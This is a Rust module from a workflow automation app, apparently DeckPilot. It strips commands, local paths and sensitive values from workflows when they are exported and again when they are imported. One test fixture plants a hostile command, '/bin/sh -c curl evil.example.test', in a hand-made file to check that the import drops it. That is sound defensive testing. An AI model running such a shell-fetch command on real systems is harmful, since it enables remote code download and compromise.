//! One workflow as a file (format 1, `kind: "deckpilot.workflow"`,
//! decision 9): what the editor exports to share a workflow and imports
//! again — as a **draft** of the workflow, never published, its triggers
//! paused.
//!
//! The file holds the workflow, the sub-workflows it calls (also imported
//! as drafts) and what it needs to run (`requires`: the graph format, the
//! action types of the actions it runs, the events it waits for or starts
//! on, the project variables it reads). Never in it: this computer's
//! command settings (the executable allow-list, *Allow running commands*),
//! a program, its arguments or a command line — the command a Run Command
//! node types is left out (one a project variable names stays a
//! reference), and so are an action node's `program`, `arguments` and
//! `command` values — a folder path typed into a Run Command node,
//! revisions, paused runs, answers, credentials or values of variables —
//! nor any value of what a workflow marks sensitive (a sensitive variable's
//! initial value, a sensitive input's default or a trigger's fixed value
//! for it, text typed for a sensitive variable, output or input): the file
//! leaves the value unset and the user types it again after the import.
//! `requires.commandsToSet` names the nodes whose command the user sets
//! again. An import checks the format and the size, removes the same
//! fields again (the file is untrusted), and names what is missing.

use std::collections::{BTreeMap, BTreeSet};

use serde::{Deserialize, Serialize};

use deckpilot_core::graph::interactive::AnswerSpec;
use deckpilot_core::graph::{Mapping, NodeKind};
use deckpilot_core::trigger::{TriggerKind, TriggerValue};
use deckpilot_core::{Profile, Workflow, WorkflowId};

use crate::PortabilityError;

/// Format of [`WorkflowFile`] this build reads and writes.
pub const WORKFLOW_FILE_FORMAT: u32 = 1;
/// [`WorkflowFile::kind`].
pub const WORKFLOW_FILE_KIND: &str = "deckpilot.workflow";
/// Largest file read.
pub const MAX_WORKFLOW_FILE_BYTES: usize = 2 * 1024 * 1024;
/// Sub-workflows a file carries at most.
pub const MAX_SUB_WORKFLOWS: usize = 32;

/// What a workflow needs to run.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Requirements {
    /// The graph format (`deckpilot_core::graph::GRAPH_VERSION`).
    pub graph_version: u32,
    /// Action types of the actions its nodes run.
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    pub actions: BTreeSet<String>,
    /// Events it starts on or waits for.
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    pub event_sources: BTreeSet<String>,
    /// Keys of the project variables it reads (`projects.current.<key>`).
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    pub project_variables: BTreeSet<String>,
    /// Nodes (`<workflow id>/<node id>`) whose command or program the file
    /// leaves out: the user sets it after the import.
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    pub commands_to_set: BTreeSet<String>,
}

/// One workflow, shared as a file.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WorkflowFile {
    pub format: u32,
    pub kind: String,
    /// The DeckPilot version that wrote it.
    pub exported_by: String,
    pub workflow: Workflow,
    pub requires: Requirements,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub sub_workflows: Vec<Workflow>,
}

/// A workflow file read for import: the drafts to keep and what the
/// profile lacks to run them.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WorkflowImport {
    /// The workflow, then its sub-workflows: each to be kept as a draft,
    /// triggers paused.
    pub drafts: Vec<Workflow>,
    /// Action types the profile has no action of.
    pub missing_actions: Vec<String>,
    /// Project variables not defined in the profile.
    pub missing_project_variables: Vec<String>,
    /// Nodes whose command or program the user sets after the import.
    pub commands_to_set: Vec<String>,
}

/// Parameters of an action node that may name a program or its arguments.
const COMMAND_PARAMETERS: &[&str] = &["program", "arguments", "command", "args", "executable"];

/// An action node's working folder, which may be typed as a path.
const WORKING_FOLDER: &str = "workingDirectory";

/// A path typed as is (no reference) that names a folder of this computer.
fn is_machine_path(mapping: &Mapping) -> bool {
    let Mapping::Template { template } = mapping else {
        return false;
    };
    let text = template.trim();
    !text.contains("{{")
        && (text.starts_with('/')
            || text.starts_with('~')
            || text.starts_with("\\\\")
            || text.as_bytes().get(1) == Some(&b':'))
}

/// `workflow` without what belongs to this computer or names a program:
/// a Run Command node's typed command and folder path, and an action
/// node's program and arguments. Adds the nodes left without a command
/// to `removed` (`<workflow id>/<node id>`).
fn portable(workflow: &Workflow, removed: &mut BTreeSet<String>) -> Workflow {
    portable_with(workflow, removed, true)
}

/// [`portable`]; `actions`: also an action node's program and arguments
/// (the workflow file), else only the decision nodes' commands (a whole
/// configuration export, where `system.run-command` keeps its own rules).
fn portable_with(workflow: &Workflow, removed: &mut BTreeSet<String>, actions: bool) -> Workflow {
    let mut workflow = workflow.clone();
    let id = workflow.id;
    if let Some(graph) = &mut workflow.graph {
        for node in &mut graph.nodes {
            match &mut node.kind {
                NodeKind::Command(command) | NodeKind::Terminal(command) => {
                    if command
                        .working_directory
                        .as_ref()
                        .is_some_and(is_machine_path)
                    {
                        command.working_directory = None;
                    }
                    // A typed command (literal or a template) is a program
                    // and its arguments; a variable's or an output's
                    // reference names none.
                    if let Mapping::Template { template } = &mut command.command {
                        if !template.is_empty() {
                            removed.insert(format!("{id}/{}", node.id));
                        }
                        template.clear();
                    }
                }
                NodeKind::Action {
                    overrides,
                    mappings,
                    ..
                } if actions => {
                    let mut dropped = false;
                    for key in COMMAND_PARAMETERS {
                        dropped |= mappings.remove(*key).is_some();
                    }
                    // A folder typed as a path of this computer (Run in
                    // terminal's working folder): the action's own applies.
                    if mappings.get(WORKING_FOLDER).is_some_and(is_machine_path) {
                        mappings.remove(WORKING_FOLDER);
                    }
                    // Typed, or a template without a reference.
                    if match overrides.get(WORKING_FOLDER) {
                        Some(deckpilot_core::ParameterValue::Text(_)) => true,
                        Some(deckpilot_core::ParameterValue::Template(text)) => {
                            !text.contains("{{")
                        }
                        _ => false,
                    } {
                        let mut kept = deckpilot_core::ActionParameters::new();
                        for (key, value) in overrides.iter() {
                            if key != WORKING_FOLDER {
                                kept = kept.with(key.clone(), value.clone());
                            }
                        }
                        *overrides = kept;
                    }
                    if let Ok(serde_json::Value::Object(mut values)) =
                        serde_json::to_value(&*overrides)
                    {
                        for key in COMMAND_PARAMETERS {
                            dropped |= values.remove(*key).is_some();
                        }
                        if let Ok(kept) = serde_json::from_value(serde_json::Value::Object(values))
                        {
                            *overrides = kept;
                        }
                    }
                    if dropped {
                        removed.insert(format!("{id}/{}", node.id));
                    }
                }
                _ => {}
            }
        }
    }
    workflow
}

/// Leaves out of `workflow` what a whole configuration export never
/// carries: the commands (program and arguments) and typed folders of Run
/// Command and Interactive Terminal nodes; the nodes it left without a
/// command. Actions (`system.run-command` among them) are unchanged.
pub(crate) fn strip_commands(workflow: &mut Workflow) -> BTreeSet<String> {
    let mut removed = BTreeSet::new();
    *workflow = portable_with(workflow, &mut removed, false);
    removed
}

/// Keys of the sensitive inputs of each of `workflows`, for the values a
/// Sub-workflow node gives them ([`strip_sensitive_values`]).
pub(crate) fn sensitive_inputs<'w>(
    workflows: impl IntoIterator<Item = &'w Workflow>,
) -> BTreeMap<WorkflowId, BTreeSet<String>> {
    workflows
        .into_iter()
        .map(|workflow| {
            let keys = workflow
                .inputs
                .iter()
                .filter(|input| input.sensitive)
                .map(|input| input.key.clone())
                .collect();
            (workflow.id, keys)
        })
        .collect()
}

/// Whether `template` has text of its own outside its `{{ … }}`
/// placeholders (a value typed in, not only references).
fn has_typed_text(template: &str) -> bool {
    use deckpilot_core::variables::expression::{ExpressionPart, parse_expression};
    // What does not parse (`{{ hunter2 }}`, an unclosed `{{`) is typed too.
    parse_expression(template).map_or(true, |parts| {
        parts
            .iter()
            .any(|part| matches!(part, ExpressionPart::Text(text) if !text.trim().is_empty()))
    })
}

/// A value given to something sensitive, without what was typed into it:
/// `None` when the whole mapping is typed text, else the mapping without
/// its typed fallback (references stay).
fn without_typed_value(mapping: &Mapping) -> Option<Mapping> {
    match mapping {
        Mapping::Template { template } if has_typed_text(template) => None,
        Mapping::Template { .. } => Some(mapping.clone()),
        Mapping::Output { reference, .. } => Some(Mapping::Output {
            reference: reference.clone(),
            default: None,
        }),
        Mapping::Variable { reference, .. } => Some(Mapping::Variable {
            reference: reference.clone(),
            default: None,
        }),
    }
}

/// Leaves out of `workflow` every value of what it marks sensitive: a
/// sensitive variable's initial value, a sensitive input's default and the
/// fixed value a trigger gives it, and text typed into a Set variable,
/// Output or Sub-workflow node for a sensitive variable, output or input
/// (`called`: the sensitive inputs of the workflows it calls), and the
/// typed default of a sensitive text question. References stay; the user
/// types the values again after an import. Whether anything was removed.
pub(crate) fn strip_sensitive_values(
    workflow: &mut Workflow,
    called: &BTreeMap<WorkflowId, BTreeSet<String>>,
) -> bool {
    let original = workflow.clone();
    let mut inputs = BTreeSet::new();
    for input in &mut workflow.inputs {
        if input.sensitive {
            input.default = None;
            inputs.insert(input.key.clone());
        }
    }
    let mut variables = BTreeSet::new();
    for variable in &mut workflow.variables {
        if variable.sensitive {
            variable.initial = None;
            variables.insert(variable.key.clone());
        }
    }
    let outputs: BTreeSet<String> = workflow
        .outputs
        .iter()
        .filter(|output| output.sensitive)
        .map(|output| output.key.clone())
        .collect();
    for trigger in &mut workflow.triggers {
        trigger.inputs.retain(|key, value| {
            !(inputs.contains(key) && matches!(value, TriggerValue::Fixed { .. }))
        });
    }
    let strip = |values: &mut BTreeMap<String, Mapping>, sensitive: &BTreeSet<String>| {
        let kept = std::mem::take(values)
            .into_iter()
            .filter_map(|(key, mapping)| {
                if sensitive.contains(&key) {
                    without_typed_value(&mapping).map(|mapping| (key, mapping))
                } else {
                    Some((key, mapping))
                }
            })
            .collect();
        *values = kept;
    };
    let none = BTreeSet::new();
    if let Some(graph) = &mut workflow.graph {
        for node in &mut graph.nodes {
            match &mut node.kind {
                NodeKind::SetVariable { values } => strip(values, &variables),
                NodeKind::Output { values } => strip(values, &outputs),
                NodeKind::Call {
                    workflow: target,
                    inputs: values,
                    ..
                } => strip(values, called.get(target).unwrap_or(&none)),
                NodeKind::Question(question)
                    if matches!(
                        question.answer,
                        AnswerSpec::Text {
                            sensitive: true,
                            ..
                        }
                    ) =>
                {
                    question.default = question.default.as_ref().and_then(without_typed_value);
                }
                _ => {}
            }
        }
    }
    *workflow != original
}

/// A profile's workflows for a whole configuration export: without Run
/// Command programs and arguments (this computer's, like repository
/// commands) and without values of what they mark sensitive. A workflow
/// that lost such a value has its triggers paused, so none fires without
/// it until the user resumes them.
pub(crate) fn strip_for_export(workflows: &mut [Workflow]) {
    let called = sensitive_inputs(workflows.iter());
    for workflow in workflows {
        strip_commands(workflow);
        if strip_sensitive_values(workflow, &called) && !workflow.triggers.is_empty() {
            workflow.triggers_paused = true;
        }
    }
}

/// Whether `workflow` has a Run Command or Interactive Terminal node.
pub(crate) fn has_command_nodes(workflow: &Workflow) -> bool {
    workflow.graph.as_ref().is_some_and(|graph| {
        graph
            .nodes
            .iter()
            .any(|n| matches!(n.kind, NodeKind::Command(_) | NodeKind::Terminal(_)))
    })
}

/// The workflows `workflow` calls or loops over, transitively.
fn sub_workflows(profile: &Profile, workflow: &Workflow) -> Vec<Workflow> {
    let mut seen = BTreeSet::from([workflow.id]);
    let mut queue = vec![workflow.clone()];
    let mut found = Vec::new();
    while let Some(next) = queue.pop() {
        let Some(graph) = &next.graph else { continue };
        for node in &graph.nodes {
            let called = match &node.kind {
                NodeKind::Call { workflow, .. } | NodeKind::Loop { workflow, .. } => *workflow,
                _ => continue,
            };
            if seen.insert(called)
                && let Some(sub) = profile.workflow(called)
            {
                found.push(sub.clone());
                queue.push(sub.clone());
            }
        }
    }
    found.truncate(MAX_SUB_WORKFLOWS);
    found
}

/// What `workflows` need, with `profile`'s actions.
fn requirements(profile: &Profile, workflows: &[&Workflow]) -> Requirements {
    let mut requires = Requirements {
        graph_version: deckpilot_core::graph::GRAPH_VERSION_1,
        ..Requirements::default()
    };
    for workflow in workflows {
        for trigger in &workflow.triggers {
            if let TriggerKind::Event { source, .. } = &trigger.kind {
                requires.event_sources.insert(source.clone());
            }
        }
        if let Some(graph) = &workflow.graph {
            requires.graph_version = requires.graph_version.max(graph.required_version());
            for node in &graph.nodes {
                match &node.kind {
                    NodeKind::Action { action, .. } => {
                        if let Some(instance) = profile.action(*action) {
                            requires
                                .actions
                                .insert(instance.action_type.as_str().to_owned());
                        }
                    }
                    NodeKind::WaitEvent { source, .. } => {
                        requires.event_sources.insert(source.clone());
                    }
                    _ => {}
                }
            }
        }
        for step in &workflow.steps {
            if let Some(instance) = profile.action(step.action) {
                requires
                    .actions
                    .insert(instance.action_type.as_str().to_owned());
            }
        }
        let text = serde_json::to_string(workflow).unwrap_or_default();
        for (at, _) in text.match_indices("projects.current.") {
            let rest = &text[at..];
            let end = rest
                .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '.'))
                .unwrap_or(rest.len());
            let id = rest[..end].trim_end_matches('.');
            if let Some(key) = deckpilot_core::variables::project_variables::reference_key(id) {
                requires.project_variables.insert(key.to_owned());
            }
        }
    }
    requires
}

/// The file for `workflow` of `profile`, written by `app_version`.
pub fn export_workflow(
    profile: &Profile,
    workflow: WorkflowId,
    app_version: &str,
) -> Result<WorkflowFile, PortabilityError> {
    let definition = profile
        .workflow(workflow)
        .ok_or_else(|| PortabilityError::Invalid("no such workflow".into()))?;
    let subs = sub_workflows(profile, definition);
    let all: Vec<&Workflow> = std::iter::once(definition).chain(&subs).collect();
    let mut requires = requirements(profile, &all);
    let called = sensitive_inputs(&profile.workflows);
    let mut exported = |workflow: &Workflow| {
        let mut workflow = portable(workflow, &mut requires.commands_to_set);
        // An import pauses the triggers of every workflow from a file.
        strip_sensitive_values(&mut workflow, &called);
        workflow
    };
    let workflow = exported(definition);
    let sub_workflows = subs.iter().map(&mut exported).collect();
    Ok(WorkflowFile {
        format: WORKFLOW_FILE_FORMAT,
        kind: WORKFLOW_FILE_KIND.into(),
        exported_by: app_version.into(),
        workflow,
        requires,
        sub_workflows,
    })
}

/// Reads a workflow file (untrusted): size, kind and format checked, the
/// workflows validated by their own rules when kept.
pub fn read_workflow_file(bytes: &[u8]) -> Result<WorkflowFile, PortabilityError> {
    if bytes.len() > MAX_WORKFLOW_FILE_BYTES {
        return Err(PortabilityError::TooLarge);
    }
    let value: serde_json::Value = serde_json::from_slice(bytes)?;
    if value.get("kind").and_then(|k| k.as_str()) != Some(WORKFLOW_FILE_KIND) {
        return Err(PortabilityError::NotAnArchive);
    }
    let format = value
        .get("format")
        .and_then(serde_json::Value::as_u64)
        .and_then(|f| u32::try_from(f).ok())
        .unwrap_or(0);
    if format == 0 || format > WORKFLOW_FILE_FORMAT {
        // The caller says which DeckPilot to update to (format `format`).
        return Err(PortabilityError::UnsupportedVersion(format));
    }
    let file: WorkflowFile = serde_json::from_value(value)?;
    if file.sub_workflows.len() > MAX_SUB_WORKFLOWS {
        return Err(PortabilityError::Invalid("too many sub-workflows".into()));
    }
    if let Some(graph) = &file.workflow.graph
        && graph.version > deckpilot_core::graph::GRAPH_VERSION
    {
        return Err(PortabilityError::UnsupportedVersion(graph.version));
    }
    Ok(file)
}

/// What importing `file` into `profile` keeps: every workflow as a draft
/// with its triggers paused (never published, never started by a
/// trigger), and what the profile lacks. The workflows get new ids (calls
/// between them follow), so a file never targets a workflow of the
/// profile by itself; `replace` names the workflow whose draft the main
/// workflow becomes instead.
pub fn import_workflow(
    file: WorkflowFile,
    profile: &Profile,
    replace: Option<WorkflowId>,
) -> WorkflowImport {
    let have: BTreeSet<String> = profile
        .actions
        .iter()
        .map(|a| a.action_type.as_str().to_owned())
        .collect();
    let defined: BTreeSet<String> = profile
        .project_variables
        .iter()
        .map(|d| d.key.as_str().to_owned())
        .collect();
    let workflows: Vec<Workflow> = std::iter::once(file.workflow)
        .chain(file.sub_workflows)
        .collect();
    let ids: std::collections::BTreeMap<WorkflowId, WorkflowId> = workflows
        .iter()
        .enumerate()
        .map(|(index, w)| {
            let new = match (index, replace) {
                (0, Some(target)) => target,
                _ => WorkflowId::new(),
            };
            (w.id, new)
        })
        .collect();
    // The file is untrusted: what an export leaves out is removed again.
    let mut commands_to_set: BTreeSet<String> = file
        .requires
        .commands_to_set
        .iter()
        .filter_map(|entry| {
            let (workflow, node) = entry.split_once('/')?;
            let new = ids.get(&workflow.parse().ok()?)?;
            Some(format!("{new}/{node}"))
        })
        .collect();
    let drafts = workflows
        .into_iter()
        .map(|mut workflow| {
            workflow.id = ids[&workflow.id];
            if let Some(graph) = &mut workflow.graph {
                for node in &mut graph.nodes {
                    if let NodeKind::Call {
                        workflow: called, ..
                    }
                    | NodeKind::Loop {
                        workflow: called, ..
                    } = &mut node.kind
                        && let Some(new) = ids.get(called)
                    {
                        *called = *new;
                    }
                }
            }
            let mut workflow = portable(&workflow, &mut commands_to_set);
            workflow.triggers_paused = true;
            workflow
        })
        .collect();
    WorkflowImport {
        drafts,
        missing_actions: file
            .requires
            .actions
            .into_iter()
            .filter(|a| !have.contains(a))
            .collect(),
        missing_project_variables: file
            .requires
            .project_variables
            .into_iter()
            .filter(|k| !defined.contains(k))
            .collect(),
        commands_to_set: commands_to_set.into_iter().collect(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const AFTER_MEETING: &str = include_str!("../../../docs/examples/after-meeting.workflow.json");

    fn profile() -> Profile {
        let mut profile = Profile::new("Work");
        let mut workflow: Workflow = serde_json::from_str(AFTER_MEETING).unwrap();
        workflow
            .triggers
            .push(deckpilot_core::trigger::WorkflowTrigger {
                kind: TriggerKind::Event {
                    source: "calls.meetingEnded".into(),
                    dedupe_minutes: None,
                },
                inputs: std::collections::BTreeMap::new(),
            });
        // A folder typed as a path of this computer.
        if let Some(graph) = &mut workflow.graph {
            for node in &mut graph.nodes {
                if let NodeKind::Command(command) = &mut node.kind {
                    command.working_directory = Some(Mapping::Template {
                        template: "/home/fixture/work".into(),
                    });
                }
            }
        }
        profile.workflows.push(workflow);
        profile
    }

    /// The file names what the workflow needs and nothing of this
    /// computer: no folder path, no allow-list, no command settings.
    #[test]
    fn workflow_file_never_carries_a_program_or_arguments() {
        let profile = profile();
        let file = export_workflow(&profile, profile.workflows[0].id, "0.19.0").unwrap();
        let json = serde_json::to_string(&file).unwrap();
        for local in [
            "/home/fixture/work",
            "executableAllowList",
            "allowCommands",
            "/opt/",
            "tasks\\nlist",
        ] {
            assert!(!json.contains(local), "{local} is in the file");
        }
        // The command (program and arguments) is not in the file.
        let value = serde_json::to_value(&file).unwrap();
        let command = value["workflow"]["graph"]["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .find(|n| n["type"] == "command")
            .unwrap();
        assert_eq!(
            command["command"],
            serde_json::json!({"type": "template", "template": ""})
        );
        let workflow = profile.workflows[0].id;
        assert_eq!(
            file.requires.commands_to_set,
            BTreeSet::from([format!("{workflow}/list_tasks")])
        );
        assert_eq!(file.requires.graph_version, 2);
        assert_eq!(
            file.requires.project_variables,
            BTreeSet::from(["jira_base_url".to_owned()])
        );
        assert_eq!(
            file.requires.event_sources,
            BTreeSet::from(["calls.meetingEnded".to_owned()])
        );
        // Read back and imported: a draft whose triggers are paused.
        let read = read_workflow_file(json.as_bytes()).unwrap();
        let import = import_workflow(read, &Profile::new("Other"), None);
        assert_eq!(import.drafts.len(), 1);
        assert!(import.drafts[0].triggers_paused);
        let new = import.drafts[0].id;
        assert_ne!(new, workflow, "a new id");
        assert_eq!(import.missing_project_variables, ["jira_base_url"]);
        assert_eq!(import.commands_to_set, [format!("{new}/list_tasks")]);
    }

    /// A hand-made file that carries a program anyway: the import drops it.
    #[test]
    fn an_import_drops_a_program_the_file_carries() {
        let profile = profile();
        let file = export_workflow(&profile, profile.workflows[0].id, "0.19.0").unwrap();
        let mut value = serde_json::to_value(&file).unwrap();
        for node in value["workflow"]["graph"]["nodes"].as_array_mut().unwrap() {
            if node["type"] == "command" {
                node["command"] = serde_json::json!({
                    "type": "template", "template": "/bin/sh\n-c\ncurl evil.example.test"
                });
            }
        }
        value["requires"]["commandsToSet"] = serde_json::json!([]);
        let read = read_workflow_file(value.to_string().as_bytes()).unwrap();
        let import = import_workflow(read, &profile, Some(profile.workflows[0].id));
        assert_eq!(import.drafts[0].id, profile.workflows[0].id, "replaces");
        let json = serde_json::to_string(&import.drafts).unwrap();
        assert!(
            !json.contains("/bin/sh") && !json.contains("evil"),
            "{json}"
        );
        assert_eq!(import.commands_to_set.len(), 1);
    }

    /// A Run in terminal node whose working folder is typed as a path of
    /// this computer: the file carries neither the override nor the
    /// mapping, and nothing else is lost; a folder from a variable stays.
    #[test]
    fn a_typed_working_folder_of_an_action_node_stays_on_this_computer() {
        let node = |folder: serde_json::Value| -> deckpilot_core::graph::Node {
            serde_json::from_value(serde_json::json!({
                "id": "run",
                "type": "action",
                "action": deckpilot_core::ActionInstanceId::new(),
                "overrides": {
                    "workingDirectory": folder,
                    "title": {"type": "text", "value": "kept"}
                },
                "mappings": {
                    "workingDirectory": {"type": "template", "template": "/home/fixture/www"}
                }
            }))
            .unwrap()
        };
        let mut workflow = profile().workflows[0].clone();
        workflow.graph.as_mut().unwrap().nodes.push(node(
            serde_json::json!({"type": "text", "value": "/home/fixture/www"}),
        ));
        let mut removed = BTreeSet::new();
        let json = serde_json::to_string(&portable(&workflow, &mut removed)).unwrap();
        assert!(!json.contains("/home/fixture/www"), "{json}");
        assert!(json.contains("kept"), "{json}");
        assert!(
            !removed.iter().any(|r| r.ends_with("/run")),
            "no command to set"
        );

        let mut workflow = profile().workflows[0].clone();
        workflow
            .graph
            .as_mut()
            .unwrap()
            .nodes
            .push(node(serde_json::json!({
                "type": "template", "value": "{{ projects.current.www }}"
            })));
        let json = serde_json::to_string(&portable(&workflow, &mut BTreeSet::new())).unwrap();
        assert!(json.contains("projects.current.www"), "{json}");

        // A template without a reference is a typed path too.
        let mut workflow = profile().workflows[0].clone();
        workflow
            .graph
            .as_mut()
            .unwrap()
            .nodes
            .push(node(serde_json::json!({
                "type": "template", "value": "/home/fixture/www"
            })));
        let json = serde_json::to_string(&portable(&workflow, &mut BTreeSet::new())).unwrap();
        assert!(!json.contains("/home/fixture/www"), "{json}");
    }

    /// Issue #630: values of what a workflow marks sensitive (a variable's
    /// initial value, an input's default, a trigger's fixed value, text
    /// typed for a sensitive variable or a called workflow's sensitive
    /// input) are nowhere in the exported bytes; the file still imports,
    /// the values unset, references and other values kept.
    #[test]
    #[allow(clippy::too_many_lines)] // One fixture, its export and its import.
    fn workflow_file_never_carries_a_sensitive_value() {
        use deckpilot_core::graph::{ValueKind, WorkflowInput, WorkflowVariable};
        let mut profile = profile();
        let mut sub = Workflow::new("Sign in");
        sub.graph = Some(deckpilot_core::graph::WorkflowGraph::default());
        sub.inputs.push(WorkflowInput {
            default: Some("s3cr3t-sub-default".into()),
            sensitive: true,
            ..WorkflowInput::new("pin", ValueKind::Text)
        });
        let sub_id = sub.id;
        let main = &mut profile.workflows[0];
        main.variables.push(WorkflowVariable {
            initial: Some("s3cr3t-initial-value".into()),
            sensitive: true,
            ..WorkflowVariable::new("token", ValueKind::Text)
        });
        main.variables.push(WorkflowVariable {
            initial: Some("visible-initial".into()),
            ..WorkflowVariable::new("note", ValueKind::Text)
        });
        main.inputs.push(WorkflowInput {
            default: Some("s3cr3t-input-default".into()),
            sensitive: true,
            ..WorkflowInput::new("password", ValueKind::Text)
        });
        main.inputs.push(WorkflowInput {
            default: Some("visible-default".into()),
            ..WorkflowInput::new("name", ValueKind::Text)
        });
        main.triggers[0].inputs.insert(
            "password".into(),
            TriggerValue::Fixed {
                value: "s3cr3t-trigger-value".into(),
            },
        );
        main.triggers[0].inputs.insert(
            "name".into(),
            TriggerValue::Fixed {
                value: "visible-trigger".into(),
            },
        );
        let nodes = &mut main.graph.as_mut().unwrap().nodes;
        nodes.push(
            serde_json::from_value(serde_json::json!({
                "id": "set",
                "type": "setVariable",
                "values": {
                    "token": {"type": "template", "template": "s3cr3t-typed-value"},
                    "note": {"type": "template", "template": "visible-typed"}
                }
            }))
            .unwrap(),
        );
        nodes.push(
            serde_json::from_value(serde_json::json!({
                "id": "sign_in",
                "type": "call",
                "workflow": sub_id,
                "inputs": {
                    "pin": {
                        "type": "output",
                        "reference": {"node": "set", "output": "token"},
                        "default": "s3cr3t-call-fallback"
                    }
                }
            }))
            .unwrap(),
        );
        nodes.push(
            serde_json::from_value(serde_json::json!({
                "id": "ask_pin",
                "type": "question",
                "prompt": "PIN?",
                "answer": {"type": "text", "minLength": 0, "sensitive": true},
                "default": {"type": "template", "template": "s3cr3t-question-default"}
            }))
            .unwrap(),
        );
        profile.workflows.push(sub);

        let file = export_workflow(&profile, profile.workflows[0].id, "0.21.0").unwrap();
        let bytes = serde_json::to_vec(&file).unwrap();
        let text = String::from_utf8(bytes.clone()).unwrap();
        assert!(
            !text.contains("s3cr3t"),
            "a sensitive value is exported: {text}"
        );
        for kept in [
            "visible-initial",
            "visible-default",
            "visible-trigger",
            "visible-typed",
        ] {
            assert!(text.contains(kept), "{kept} is missing: {text}");
        }
        assert_eq!(file.sub_workflows.len(), 1);

        // Imported again: the values are unset, the definitions kept.
        let read = read_workflow_file(&bytes).unwrap();
        let import = import_workflow(read, &Profile::new("Other"), None);
        assert_eq!(import.drafts.len(), 2);
        let main = &import.drafts[0];
        let token = main.variables.iter().find(|v| v.key == "token").unwrap();
        assert!(token.sensitive && token.initial.is_none());
        let password = main.inputs.iter().find(|i| i.key == "password").unwrap();
        assert!(password.sensitive && password.default.is_none());
        assert!(!main.triggers[0].inputs.contains_key("password"));
        let pin = &import.drafts[1].inputs[0];
        assert!(pin.sensitive && pin.default.is_none());
        let call = main
            .graph
            .as_ref()
            .unwrap()
            .nodes
            .iter()
            .find(|n| n.id.as_str() == "sign_in")
            .unwrap();
        let NodeKind::Call { inputs, .. } = &call.kind else {
            panic!("a call node");
        };
        assert!(
            matches!(&inputs["pin"], Mapping::Output { default: None, .. }),
            "the reference stays"
        );
    }

    #[test]
    fn typed_text_outside_placeholders() {
        assert!(has_typed_text("hunter2"));
        assert!(has_typed_text("Bearer {{ steps.a.output.b }}"));
        assert!(has_typed_text("{{ steps.a.output.b }}x"));
        assert!(has_typed_text("{{ unclosed"));
        assert!(has_typed_text("{{ hunter2 }}"));
        assert!(!has_typed_text(
            " {{ steps.a.output.b }} {{ shared.paths.root }} "
        ));
        assert!(!has_typed_text(""));
    }

    #[test]
    fn other_files_and_newer_formats_are_refused() {
        assert!(matches!(
            read_workflow_file(br#"{"kind": "deckpilot.layout", "format": 1}"#),
            Err(PortabilityError::NotAnArchive)
        ));
        assert!(matches!(
            read_workflow_file(br#"{"kind": "deckpilot.workflow", "format": 2}"#),
            Err(PortabilityError::UnsupportedVersion(2))
        ));
        let big = vec![b' '; MAX_WORKFLOW_FILE_BYTES + 1];
        assert!(matches!(
            read_workflow_file(&big),
            Err(PortabilityError::TooLarge)
        ));
    }
}
